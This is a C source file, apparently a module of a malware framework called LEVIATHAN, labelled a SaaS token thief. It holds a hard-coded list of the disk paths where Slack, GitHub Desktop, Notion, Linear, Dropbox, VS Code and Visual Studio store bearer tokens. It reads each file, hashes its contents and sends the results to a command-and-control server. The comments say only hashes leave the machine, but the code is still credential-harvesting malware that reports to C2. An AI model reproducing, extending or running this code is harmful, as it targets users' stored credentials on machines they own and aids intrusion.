/*
 * LEVIATHAN — SAAS TOKENTHIEF (Tier 7, Cloud/K8s)
 * Hoovers bearer tokens from local SaaS client caches. Targets the
 * well-known disk locations for Slack, GitHub Desktop, Notion, Linear,
 * Dropbox, and VS Code's stored tokens. Tokens are hashed (SHA3-512)
 * so the C2 wire sees only fingerprints, not credentials.
 */

#include "../include/roles.h"
#include <shlobj.h>

static const char *g_paths[] = {
    "\\AppData\\Roaming\\Slack\\storage\\slack-workspace",
    "\\AppData\\Roaming\\GitHub Desktop\\config.json",
    "\\AppData\\Roaming\\Notion\\Notion",
    "\\AppData\\Roaming\\Linear\\linear-session",
    "\\AppData\\Roaming\\Dropbox\\info.json",
    "\\AppData\\Roaming\\Code\\User\\globalStorage",
    "\\AppData\\Roaming\\Microsoft\\VS\\vsbackup\\ServiceHub\\VStoken.json",
    NULL
};

void lv_role_saas_tokenthief(void) {
    char home[MAX_PATH] = { 0 };
    if (!SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, home))) return;

    u8 digest[512];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x54484B54;       /* "THKT" */
    p += 4;

    for (u32 i = 0; g_paths[i] && p + SHA3_512_BYTES + 4 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", home, g_paths[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        HANDLE h = CreateFileA(full, GENERIC_READ, FILE_SHARE_READ, NULL,
                                OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h == INVALID_HANDLE_VALUE) continue;

        /* Read up to 4 KB per file; only fingerprint the prefix. */
        u8 buf[4096];
        DWORD got = 0;
        if (ReadFile(h, buf, sizeof(buf), &got, NULL) && got > 0) {
            u8 fp[SHA3_512_BYTES];
            sha3_512(buf, got, fp);
            if (p + SHA3_512_BYTES + 1 < sizeof(digest)) {
                digest[p++] = (u8)i;
                memcpy(digest + p, fp, SHA3_512_BYTES);
                p += SHA3_512_BYTES;
            }
        }
        CloseHandle(h);
    }

    if (p > 4) lv_c2_send(digest, p);
}
